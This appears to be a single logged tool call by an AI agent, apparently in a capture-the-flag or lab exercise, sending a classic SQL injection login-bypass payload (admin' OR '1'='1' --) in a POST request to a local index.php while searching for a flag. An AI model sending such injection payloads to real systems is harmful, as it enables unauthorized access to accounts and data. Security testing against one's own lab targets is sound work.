# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送第一个SQL注入Payload测试用户名绕过

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check response for flag or auth success","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=admin' OR '1'='1' -- \u0026password=test","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32827/index.php"},"human_readable_thought":"发送第一个SQL注入Payload测试用户名绕过","identifier":"sqli_username_test1","next_movements":[{"id":"test_auth_bypass","op":"doing"}]}
```

